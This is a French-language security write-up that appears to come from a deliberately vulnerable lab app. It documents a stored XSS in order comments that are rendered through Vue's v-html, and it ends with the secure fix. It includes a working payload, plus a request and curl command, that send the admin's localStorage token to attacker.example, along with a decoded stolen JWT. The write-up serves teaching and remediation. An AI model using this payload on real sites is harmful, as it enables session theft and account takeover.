# VULN-05 — XSS Stocké sur les commentaires d'ordre

**Surface :** `POST /api/orders/:id/comments` (stockage) + `CommentList.vue` (rendu `v-html`)
**Fichier vulnérable :** `frontend/src/components/CommentList.vue`

## A. Stockage du payload

### Payload

```html
<img src=x onerror="fetch('http://attacker.example/steal?token='+localStorage.getItem('garagehub_token'))">
```

### Requête

```http
POST /api/orders/1/comments HTTP/1.1
Host: localhost:4000
Authorization: Bearer <USER1_TOKEN>
Content-Type: application/json

{ "content": "<img src=x onerror=\"fetch('http://attacker.example/steal?token='+localStorage.getItem('garagehub_token'))\">" }
```

```bash
curl -i -X POST http://localhost:4000/api/orders/1/comments \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"content":"<img src=x onerror=\"fetch(\\\"http://attacker.example/steal?token=\\\"+localStorage.getItem(\\\"garagehub_token\\\"))\">"}'
```

### Réponse (stockage accepté)

```http
HTTP/1.1 201 Created

{
  "id": 1,
  "orderId": 1,
  "userId": 1,
  "content": "<img src=x onerror=\"fetch('http://attacker.example/steal?token='+localStorage.getItem('garagehub_token'))\">",
  "createdAt": "2026-06-18T..."
}
```

## B. Déclenchement (rendu)

1. Ouvrir `http://localhost:3000/orders/1` dans le navigateur en tant que **n'importe quel** utilisateur ayant accès à l'ordre (l'admin ou `user1`).
2. Vue exécute `v-html="comment.content"` → le `<img>` est inséré dans le DOM.
3. `src=x` échoue → `onerror` se déclenche → `fetch()` exfiltre le token vers `attacker.example`.

### Trace observable dans l'onglet Network

```http
GET /steal?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MyzcOiJhZG1pbiIsImlzQWRtaW4iOnRydWUsImlhdCI6MTcxODcxMTAwMCwiZXhwIjoxNzE5MzE1ODAwfQ.5fL3K... HTTP/1.1
Host: attacker.example
```

→ Token JWT de l'admin volé (couplage avec **VULN-11** — token en `localStorage`).

## Décodage du token volé sur jwt.io

```json
{
  "id": 3,
  "email": "admin@test.local",
  "role": "admin",
  "isAdmin": true,
  "iat": 1718711000,
  "exp": 1719315800
}
```

→ Réutilisable directement en `Authorization: Bearer …` pour 7 jours (cf. VULN-09).

## Réponse sécurisée (branche `secure`)

1. **Front** : `CommentList.vue` rend avec `{{ comment.content }}` (échappement HTML automatique). Le `<img>` est affiché comme texte brut.
2. **Back** : `POST /api/orders/:id/comments` valide `content` (string, longueur ≤ 2000) et ownership.
3. **Headers** : Helmet pose une CSP stricte `default-src 'none'` qui bloquerait `fetch('http://attacker.example/…')` même si un XSS était réintroduit.

```http
HTTP/1.1 201 Created

{ "id": 1, "content": "<img src=x onerror=...>", ... }   # stocké tel quel mais rendu inerte
```

Vue affiche littéralement : `<img src=x onerror="fetch(...)">`.

## Capture (optionnel)

> `screenshots/vuln-05-xss-payload.png` (payload soumis), `screenshots/vuln-05-xss-network.png` (requête sortante vers attacker).
